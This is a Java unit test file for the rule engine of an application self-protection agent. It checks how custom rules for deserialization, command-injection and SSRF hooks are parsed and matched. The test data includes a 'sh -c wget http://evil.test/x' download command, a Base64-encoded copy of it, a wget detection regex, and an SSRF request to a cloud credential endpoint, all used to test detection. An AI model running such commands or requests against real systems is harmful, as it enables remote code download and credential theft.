package io.ohmyrasp.agent.decision;

import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertFalse;
import static org.junit.jupiter.api.Assertions.assertNotNull;
import static org.junit.jupiter.api.Assertions.assertNull;
import static org.junit.jupiter.api.Assertions.assertTrue;

import io.ohmyrasp.agent.config.StartupSettings;
import io.ohmyrasp.agent.semantic.SemanticConfig;
import java.nio.charset.StandardCharsets;
import java.util.Base64;
import java.util.Collections;
import java.util.List;
import java.util.Map;
import org.junit.jupiter.api.Test;

final class DeclarativeRuleEngineTest {

  @Test
  void invalidConjunctionNeverTurnsIntoAPartialMatch() {
    String prefix = "{\"rules\":[{\"id\":\"sample_rule\",\"hook\":\"request\",\"type\":\"declarative\",";
    String valid = "{\"field\":\"arg.contains\",\"op\":\"==\",\"value\":\"sample\"}";
    assertEquals(1, DeclarativeRuleEngine.fromControlAndPolicy(null, prefix + "\"when\":[" + valid + "]}]}").size());
    assertFalse(DeclarativeRuleEngine.fromControlAndPolicy(null, prefix + "\"when\":[" + valid + ",{}]}]}").isActive());
    assertFalse(DeclarativeRuleEngine.fromControlAndPolicy(null, prefix + "\"when\":[" + valid
        + "],\"expression\":\"missing.field == 1\"}]}").isActive());
  }

  @Test
  void emptyEngineHasZeroHookMaskAndNeverMatches() {
    assertFalse(DeclarativeRuleEngine.EMPTY.isActive());
    assertEquals(0, DeclarativeRuleEngine.EMPTY.hookMask);
    assertFalse(DeclarativeRuleEngine.EMPTY.hasHook(SemanticConfig.HOOK_COMMAND));
    DeclarativeRule.Context ctx =
        new DeclarativeRule.Context(
            "anything", true, "GET", "/api", "", Collections.<String, String>emptyMap(),
            Collections.<String, List<String>>emptyMap(), "", null, null);
    assertNull(
        DeclarativeRuleEngine.EMPTY.evaluate(
            SemanticConfig.HOOK_COMMAND, ctx, ControlSnapshot.startup(StartupSettings.Mode.BLOCK)));
  }

  @Test
  void parsesCustomRulesFromControlDocumentWithDefaultLogActionAndExplicitBlock() {
    String json =
        "{"
            + "\"mode\":\"block\","
            + "\"revision\":7,"
            + "\"custom_rules\":["
            + "  {"
            + "    \"id\":\"zero_day_gadget_log\","
            + "    \"hook\":\"deserialization\","
            + "    \"when\":["
            + "      {\"field\":\"arg\",\"op\":\"contains\",\"value\":\"EvilGadget\"},"
            + "      {\"field\":\"stack\",\"op\":\"prefix\",\"value\":\"com.acme.rpc.\"}"
            + "    ]"
            + "  },"
            + "  {"
            + "    \"id\":\"zero_day_cmd_block\","
            + "    \"hook\":\"command\","
            + "    \"action\":\"block\","
            + "    \"confidence\":98,"
            + "    \"message\":\"Blocked 0-day command sink\","
            + "    \"outside_request\":true,"
            + "    \"arg_regex\":\"(?i)wget\\\\s+http://evil\\\\.test\","
            + "    \"request_uri_prefix\":\"/api/v1/export\","
            + "    \"request_correlated\":true"
            + "  },"
            + "  {"
            + "    \"id\":\"bad_regex_skipped\","
            + "    \"hook\":\"sql\","
            + "    \"arg_regex\":\"[unclosed\""
            + "  }"
            + "]"
            + "}";

    ControlDocument.Parsed parsed = ControlDocument.parse(json);
    assertEquals(2, parsed.customRules.size(), "malformed rule must be skipped without dropping valid ones");

    ControlSnapshot snap =
        ControlSnapshot.startup(StartupSettings.Mode.BLOCK)
            .apply(parsed, ControlSnapshot.startup(StartupSettings.Mode.BLOCK));
    DeclarativeRuleEngine engine = snap.declarativeRules;
    assertTrue(engine.isActive());
    assertTrue(engine.hasHook(SemanticConfig.HOOK_DESERIALIZATION));
    assertTrue(engine.hasHook(SemanticConfig.HOOK_COMMAND));
    assertFalse(engine.hasHook(SemanticConfig.HOOK_SQL));

    // 1. Stack + arg match on deserialization (default action = log)
    DeclarativeRule.Context deserMatch =
        new DeclarativeRule.Context(
            "com.acme.EvilGadget",
            true,
            "POST",
            "/rpc",
            "",
            Collections.<String, String>emptyMap(),
            Collections.<String, List<String>>emptyMap(),
            "",
            null,
            new String[] {"com.acme.rpc.Endpoint.handle", "java.io.ObjectInputStream.readObject"});
    DeclarativeRule.Match m1 =
        engine.evaluate(SemanticConfig.HOOK_DESERIALIZATION, deserMatch, snap);
    assertNotNull(m1);
    assertEquals("zero_day_gadget_log", m1.ruleId);
    assertFalse(m1.blocksByRule, "default action must be log");
    assertFalse(m1.outsideRequest);

    // Non-matching stack frame must NOT match
    DeclarativeRule.Context deserMiss =
        new DeclarativeRule.Context(
            "com.acme.EvilGadget",
            true,
            "POST",
            "/rpc",
            "",
            Collections.<String, String>emptyMap(),
            Collections.<String, List<String>>emptyMap(),
            "",
            null,
            new String[] {"org.apache.SafeLoader.load"});
    assertNull(engine.evaluate(SemanticConfig.HOOK_DESERIALIZATION, deserMiss, snap));

    // 2. Request-correlated Base64 parameter + URI prefix + regex on command (explicit block)
    String b64 = Base64.getEncoder().encodeToString("wget http://evil.test/x".getBytes(StandardCharsets.UTF_8));
    Map<String, List<String>> params =
        Collections.singletonMap("job", Collections.singletonList(b64));
    DeclarativeRule.Context cmdMatch =
        new DeclarativeRule.Context(
            "sh -c wget http://evil.test/x",
            true,
            "POST",
            "/api/v1/export/run",
            "",
            Collections.<String, String>emptyMap(),
            params,
            "",
            null,
            null);
    DeclarativeRule.Match m2 = engine.evaluate(SemanticConfig.HOOK_COMMAND, cmdMatch, snap);
    assertNotNull(m2);
    assertEquals("zero_day_cmd_block", m2.ruleId);
    assertTrue(m2.blocksByRule);
    assertTrue(m2.outsideRequest);
    assertEquals(98, m2.confidence);

    // Same command on wrong URI must NOT match
    DeclarativeRule.Context cmdWrongUri =
        new DeclarativeRule.Context(
            "sh -c wget http://evil.test/x",
            true,
            "POST",
            "/healthz",
            "",
            Collections.<String, String>emptyMap(),
            params,
            "",
            null,
            null);
    assertNull(engine.evaluate(SemanticConfig.HOOK_COMMAND, cmdWrongUri, snap));
  }

  @Test
  void parsesDeclarativeRulesFromCloudPolicyAndHonorsPerRuleAlgorithmDisable() {
    String policyJson =
        "{"
            + "\"version\":3,"
            + "\"status\":\"active\","
            + "\"rules\":["
            + "  {\"id\":\"builtin_1\",\"hook\":\"sql\",\"algorithm\":\"sql_userinput\",\"expression\":\"algorithm == \\\"sql_userinput\\\"\"},"
            + "  {\"id\":\"cloud_cve_2026_0001\",\"type\":\"declarative\",\"hook\":\"ssrf\",\"action\":\"block\","
            + "   \"expression\":\"arg.contains == \\\"169.254.170.2\\\" && request.header.x-forwarded-for contains \\\"10.\\\"\"}"
            + "]"
            + "}";
    String controlJson =
        "{"
            + "\"mode\":\"block\","
            + "\"policy\":\"" + policyJson.replace("\\", "\\\\").replace("\"", "\\\"") + "\","
            + "\"algorithms\":{\"cloud_cve_2026_0001\":true}"
            + "}";

    ControlSnapshot startup = ControlSnapshot.startup(StartupSettings.Mode.BLOCK);
    ControlSnapshot active = startup.apply(ControlDocument.parse(controlJson), startup);
    assertEquals(1, active.declarativeRules.size());
    assertTrue(active.declarativeRules.hasHook(SemanticConfig.HOOK_SSRF));
    assertFalse(active.declarativeRules.hasHook(SemanticConfig.HOOK_SQL));

    DeclarativeRule.Context ctx =
        new DeclarativeRule.Context(
            "http://169.254.170.2/v2/credentials",
            true,
            "GET",
            "/proxy",
            "",
            Collections.singletonMap("x-forwarded-for", "10.0.0.9"),
            Collections.<String, List<String>>emptyMap(),
            "",
            null,
            null);
    DeclarativeRule.Match match = active.declarativeRules.evaluate(SemanticConfig.HOOK_SSRF, ctx, active);
    assertNotNull(match);
    assertEquals("cloud_cve_2026_0001", match.ruleId);
    assertTrue(match.blocksByRule);

    // Disabling the declarative rule via algorithms map suppresses it cleanly.
    String disabledJson = controlJson.replace("\"cloud_cve_2026_0001\":true", "\"cloud_cve_2026_0001\":false");
    ControlSnapshot disabled = active.apply(ControlDocument.parse(disabledJson), startup);
    assertNull(disabled.declarativeRules.evaluate(SemanticConfig.HOOK_SSRF, ctx, disabled));
    assertTrue(disabled.generation > active.generation);
  }
}
